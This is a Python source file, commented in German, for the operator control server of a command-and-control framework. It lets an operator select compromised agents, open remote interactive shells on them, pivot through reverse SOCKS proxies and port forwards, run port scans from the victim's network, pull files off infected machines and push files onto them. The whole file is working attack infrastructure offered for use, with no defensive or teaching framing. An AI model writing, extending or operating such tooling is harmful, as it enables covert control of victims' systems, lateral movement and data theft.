"""Terminal-Kontrollkanal zum C2 (TLS, Token-Auth).

Zeilenprotokoll, damit es sich auch skripten laesst. Shell- und Dateidaten laufen
base64-geframed, Ereignisse als `evt <json>` — beides kann sich nicht ins Gehege
kommen, weil alles zeilenbasiert bleibt.

Befehle (Client -> Server):
  auth <token>                  Anmeldung (erste Zeile)
  sessions                      JSON-Liste der Agenten
  use <id>                      Agent waehlen
  verb <text>                   Verb / x-Kommando senden
  shell                         PTY oeffnen          -> ok <ssid>, dann `sh <b64>`
  in <b64>                      Tastatureingabe im Shell-Modus
  shell-close                   Shell beenden
  socks on|off|status [port]    Reverse-SOCKS
  fwd list|add|del ...          Port-Forward-Regeln
  scan <hosts> <ports>          CONNECT-Scan
  get <pfad>                    Download (Server -> Client, chunked)
  put <name> <size> <hash>      Upload-Ankuendigung, dann put-data/put-end
  kill | quit

Antworten: `ok [text]`, `err <text>`, `list <json>`, `xfer-part <b64>`,
`xfer-end <json>`, sowie `evt <json>` fuer Live-Ereignisse.
"""
import asyncio
import base64
import json
import secrets

from . import proto as P
from .pivot import SocksServer, Forward


def b64(d):
    return base64.b64encode(d).decode()


class ControlServer:
    def __init__(self, hub, token, host, port, ssl_ctx, loot):
        self.hub, self.token = hub, token
        self.host, self.port, self.ssl = host, port, ssl_ctx
        self.loot = loot
        self.server = None
        self.socks = None
        self.forwards = {}
        self.clients = set()

    async def start(self):
        self.server = await asyncio.start_server(self.handle, self.host, self.port,
                                                 ssl=self.ssl)
        self.port = self.server.sockets[0].getsockname()[1]

    async def stop(self):
        if self.server:
            self.server.close()
            await self.server.wait_closed()
        for t in list(self.clients):
            t.cancel()

    # ---------- Verbindung ----------
    async def handle(self, reader, writer):
        peer = writer.get_extra_info("peername")
        me = asyncio.current_task()
        self.clients.add(me)
        st = {"s": None, "shell": None, "shell_task": None,
              "put": None, "evq": self.hub.subscribe(), "closed": False}

        async def send(line):
            if st["closed"]:
                return
            try:
                writer.write((line + "\n").encode())
                await writer.drain()
            except (ConnectionError, OSError, AttributeError, RuntimeError):
                pass

        async def pump_events():
            while True:
                evt = await st["evq"].get()
                if evt.get("t") == "stream" and "d" in evt:
                    evt = dict(evt, d=b64(evt["d"]))
                await send("evt " + json.dumps(evt, default=str))

        ev_task = asyncio.create_task(pump_events())
        try:
            try:
                line = await asyncio.wait_for(reader.readline(), 10)
            except asyncio.TimeoutError:
                await send("err auth-Timeout")
                return
            parts = line.decode(errors="replace").strip().split(" ", 1)
            if len(parts) != 2 or parts[0] != "auth" or \
                    not secrets.compare_digest(parts[1], self.token):
                await send("err Token falsch")
                return
            await send(f"ok {self.hub.t.name} {P.VERSION} {peer[0] if peer else '?'}")

            while True:
                raw = await reader.readline()
                if not raw:
                    break
                line = raw.decode(errors="replace").rstrip("\r\n")
                if not line:
                    continue
                cmd, _, arg = line.partition(" ")
                try:
                    keep = await self.dispatch(st, cmd, arg, send)
                except Exception as exc:           # nie die Verbindung wegwerfen
                    await send(f"err {type(exc).__name__}: {exc}")
                    keep = True
                if not keep:
                    break
        except (ConnectionError, OSError):
            pass
        finally:
            st["closed"] = True
            ev_task.cancel()
            if st["shell_task"]:
                st["shell_task"].cancel()
            self.hub.unsubscribe(st["evq"])
            if st["shell"]:
                self.hub.close_stream(st["shell"])
            self.clients.discard(me)
            try:
                writer.close()
            except Exception:
                pass

    # ---------- Helfer ----------
    def session(self, st):
        short = st["s"]
        if not short and len(self.hub.sessions) == 1:
            short = next(iter(self.hub.sessions)).hex()
            st["s"] = short
        s = self.hub.by_id(short) if short else None
        if not s:
            raise RuntimeError("keine Session gewaehlt (use <id>)")
        return s

    # ---------- Befehle ----------
    async def dispatch(self, st, cmd, arg, send):
        if cmd == "quit":
            await send("ok bye")
            return False
        if cmd == "sessions":
            await send("list " + json.dumps([s.info() for s in self.hub.sessions.values()]))
            return True
        if cmd == "use":
            s = self.hub.by_id(arg.strip())
            if not s:
                await send("err unbekannte Session")
                return True
            st["s"] = s.short
            await send("ok " + json.dumps(s.info()))
            return True
        if cmd == "kill":
            await self.hub.drop(self.session(st))
            await send("ok")
            return True
        if cmd == "verb":
            if arg.strip():
                self.hub.verb(self.session(st), arg)
            await send("ok")
            return True

        if cmd == "shell":
            sock_stream = await self.hub.open_pty(self.session(st))
            st["shell"] = sock_stream
            await send(f"ok {sock_stream.sid}")

            async def shell_pump():
                try:
                    while True:
                        data = await sock_stream.consumer.get()
                        if data is None:
                            break
                        await send("sh " + b64(data))
                    await send("sh-end")
                    st["shell"] = None
                except (asyncio.CancelledError, Exception):
                    pass

            st["shell_task"] = asyncio.create_task(shell_pump())
            return True
        if cmd == "in":
            if st["shell"]:
                self.hub.write_stream(st["shell"], base64.b64decode(arg))
            return True
        if cmd == "shell-close":
            if st["shell"]:
                sock_stream = st["shell"]
                st["shell"] = None
                self.hub.close_stream(sock_stream)
                if st["shell_task"]:
                    st["shell_task"].cancel()
            await send("ok")
            return True

        if cmd == "socks":
            return await self.socks_cmd(st, arg, send)
        if cmd == "fwd":
            return await self.fwd_cmd(st, arg, send)
        if cmd == "scan":
            return await self.scan_cmd(st, arg, send)
        if cmd == "get":
            return await self.get_cmd(st, arg, send)
        if cmd == "put":
            return await self.put_begin(st, arg, send)
        if cmd == "put-data":
            if st["put"]:
                st["put"]["parts"].append(base64.b64decode(arg))
            return True
        if cmd == "put-end":
            return await self.put_end(st, send)

        await send("err unbekannt")
        return True


    async def socks_cmd(self, st, arg, send):
        sub, _, port = arg.partition(" ")
        if sub == "on":
            if self.socks and self.socks.running:
                await send(f"ok {self.socks.port}")
                return True
            self.socks = SocksServer(self.hub, self.session(st), int(port or 1080))
            await self.socks.start()
            await send(f"ok {self.socks.port}")
        elif sub == "off":
            if self.socks:
                await self.socks.stop()
                self.socks = None
            await send("ok")
        elif sub == "status":
            await send(f"ok {'on' if self.socks and self.socks.running else 'off'}")
        else:
            await send("err socks on|off|status [port]")
        return True

    async def fwd_cmd(self, st, arg, send):
        sub, _, rest = arg.partition(" ")
        if sub == "list":
            await send("list " + json.dumps([
                {"name": k, "bind": v.bind_port, "target": v.target}
                for k, v in self.forwards.items()]))
        elif sub == "add":
            port_s, _, target = rest.partition(" ")
            if not target:
                await send("err fwd add <port|0> <ziel>")
                return True
            fwd = Forward(self.hub, self.session(st), int(port_s or 0), target)
            await fwd.start()
            name = str(fwd.bind_port)
            self.forwards[name] = fwd
            await send(f"ok {name} {fwd.bind_port} {target}")
        elif sub == "del":
            fwd = self.forwards.pop(rest.strip(), None)
            if fwd:
                await fwd.stop()
            await send("ok" if fwd else "err unbekannt")
        else:
            await send("err fwd list|add|del")
        return True

    async def scan_cmd(self, st, arg, send):
        hosts, _, ports = arg.partition(" ")
        if not hosts.strip() or not ports.strip():
            await send("err scan <hosts> <ports>")
            return True
        hlist = [h for h in hosts.replace(",", " ").split() if h]
        plist = []
        for part in ports.replace(",", " ").split():
            if "-" in part:
                a, b = part.split("-", 1)
                plist += list(range(int(a), int(b) + 1))
            elif part.isdigit():
                plist.append(int(part))
        plist = plist[:2048]
        asyncio.create_task(self.hub.scan(self.session(st), hlist, plist))
        await send(f"ok {len(hlist) * len(plist)}")
        return True

    async def get_cmd(self, st, path, send):
        try:
            name, data = await self.hub.request_file(self.session(st), path.strip())
        except Exception as exc:
            await send(f"err {exc}")
            return True
        for off in range(0, len(data), 2000):
            await send("xfer-part " + b64(data[off:off + 2000]))
        await send(f"xfer-end {json.dumps({'name': name, 'size': len(data)})}")
        return True

    async def put_begin(self, st, arg, send):
        parts = arg.split(" ")
        if len(parts) != 3:
            await send("err put <name> <size> <hash>")
            return True
        name, size, digest = parts
        st["put"] = {"name": name, "size": int(size), "hash": digest, "parts": []}
        await send("ok")
        return True

    async def put_end(self, st, send):
        if not st["put"]:
            await send("err kein Upload aktiv")
            return True
        up = st["put"]
        st["put"] = None
        data = b"".join(up["parts"])
        if len(data) != up["size"] or f"{P.fnv64(data):016x}" != up["hash"]:
            await send("err Pruefsumme/Groesse")
            return True
        self.hub.push_file(self.session(st), up["name"], data)
        await send(f"ok {len(data)}")
        return True

